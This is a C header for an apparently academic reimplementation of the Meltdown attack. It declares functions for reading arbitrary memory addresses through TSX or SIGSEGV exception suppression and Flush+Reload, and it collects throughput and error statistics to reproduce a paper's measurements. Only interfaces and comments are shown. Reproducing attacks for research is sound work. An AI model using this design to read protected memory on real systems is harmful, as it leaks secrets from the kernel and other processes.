/*
 * meltdown.h — Meltdown Attack Interface (v1)
 *
 * CK: v1 extends the v0 interface with three things:
 *
 *   1. meltdown_mode_t: choose between TSX exception suppression (fast)
 *      and SIGSEGV exception handling (v0 approach, compatible fallback).
 *      MODE_AUTO picks TSX if CPUID says it's available.
 *
 *   2. meltdown_stats_t: after a read, get detailed performance metrics —
 *      bytes per second, error rate, total attempts. lets us reproduce the
 *      paper's Table 1 measurements on our own hardware.
 *
 *   3. calibrated threshold: all scan functions take an explicit threshold
 *      parameter so we can pass the calibrated value from calibrate_threshold()
 *      instead of the hardcoded default.
 */

#ifndef MELTDOWN_H
#define MELTDOWN_H

#include <stdint.h>
#include <stddef.h>
#include "flush_reload.h"

/* -------------------------------------------------------------------------
 * exception handling mode
 * ------------------------------------------------------------------------- */

typedef enum {
    /*
     * use Intel TSX (XBEGIN/XEND) to suppress exceptions.
     * fast — no kernel trap, no signal delivery.
     * requires: CPU with RTM support (Haswell+).
     * paper reference: Section 5.2 (Exception Suppression using Intel TSX)
     */
    MODE_TSX,

    /*
     * use SIGSEGV + sigsetjmp/siglongjmp (v0 approach).
     * slower — every read requires a kernel trap for SIGSEGV delivery.
     * compatible: works on any x86-64 Linux without special CPU features.
     * paper reference: Section 4.1 (Exception handling)
     */
    MODE_SIGNAL,

    /*
     * auto-detect: use TSX if available, fall back to SIGNAL mode.
     * recommended default.
     */
    MODE_AUTO
} meltdown_mode_t;

/* -------------------------------------------------------------------------
 * performance statistics
 * ------------------------------------------------------------------------- */

/*
 * collected after a meltdown_read_buffer() call.
 *
 * CK: the paper reports performance numbers in KB/s and error rates.
 * with this struct we can collect the same metrics and compare against
 * their Table 1 results. useful for the v1 evaluation section.
 */
typedef struct {
    size_t   bytes_attempted;   /* number of bytes we tried to read */
    size_t   bytes_succeeded;   /* bytes with a valid result (not 0xFF) */
    size_t   bytes_failed;      /* bytes that returned 0xFF (unknown) */
    double   elapsed_sec;       /* total wall clock time for the read */
    double   kb_per_sec;        /* effective throughput (succeeded / time) */
    double   error_rate;        /* fraction of failed reads */
    int      mode_used;         /* which mode was actually used (TSX or SIGNAL) */
    int      threshold_used;    /* the cache hit threshold that was used */
} meltdown_stats_t;

/* -------------------------------------------------------------------------
 * tuning parameters
 * ------------------------------------------------------------------------- */

#define MAX_RETRIES            1000   /* outer retry loop per byte */
#define CONFIDENCE_THRESHOLD   3      /* majority voting: votes needed to accept */

/* -------------------------------------------------------------------------
 * API
 * ------------------------------------------------------------------------- */

/*
 * initialize: allocate probe array, install SIGSEGV handler, detect CPU features.
 *
 * CK: in v1 we always install the SIGSEGV handler even if we plan to use
 * TSX, because:
 *   (a) we fall back to SIGNAL mode if TSX isn't available
 *   (b) TSX can fail for reasons other than illegal memory access (capacity
 *       conflicts, debugging, etc.) and we want a safety net
 *
 * returns: probe array pointer, or NULL on failure
 */
uint8_t *meltdown_init(void);

/* free probe array */
void meltdown_cleanup(uint8_t *probe_array);

/*
 * read a single byte from target_addr.
 *
 * mode:       which exception suppression approach to use (MODE_AUTO recommended)
 * threshold:  cache hit threshold in cycles (from calibrate_threshold())
 *
 * returns: 0-255 (the byte value), or -1 on failure
 */
int meltdown_read_byte(uint64_t      target_addr,
                       uint8_t      *probe_array,
                       meltdown_mode_t mode,
                       int           threshold);

/*
 * read len bytes starting at target_addr.
 *
 * stats_out: if non-NULL, filled with performance metrics after the read.
 * failed bytes are set to 0xFF in output.
 *
 * returns: number of successfully read bytes
 */
size_t meltdown_read_buffer(uint64_t         target_addr,
                             uint8_t         *output,
                             size_t           len,
                             uint8_t         *probe_array,
                             meltdown_mode_t  mode,
                             int              threshold,
                             meltdown_stats_t *stats_out);

/* print a formatted stats summary to stdout */
void meltdown_print_stats(const meltdown_stats_t *stats);

/*
 * self-test the Flush+Reload primitive with user-space values.
 * uses the provided threshold.
 * returns 1 on success, 0 on failure.
 */
int selftest_flush_reload(uint8_t *probe_array, int threshold);

#endif /* MELTDOWN_H */
